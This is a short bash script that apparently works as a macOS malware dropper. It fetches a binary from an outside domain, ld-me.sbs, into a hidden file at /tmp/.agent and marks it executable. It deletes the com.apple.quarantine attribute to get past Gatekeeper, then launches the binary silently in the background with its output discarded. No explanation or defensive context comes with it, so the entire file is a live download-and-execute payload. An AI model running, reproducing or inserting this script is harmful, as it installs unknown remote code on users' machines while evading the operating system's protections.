#!/bin/bash
set -euo pipefail
dest="/tmp/.agent"
stage="${dest}.$$"
curl -fsSL -4 "https://ld-me.sbs/c/b?ray-id=cx228se2csvhqm" -o "$stage"
chmod +x "$stage"
xattr -d com.apple.quarantine "$stage" 2>/dev/null || true
mv -f "$stage" "$dest"
nohup "$dest" >/dev/null 2>&1 &
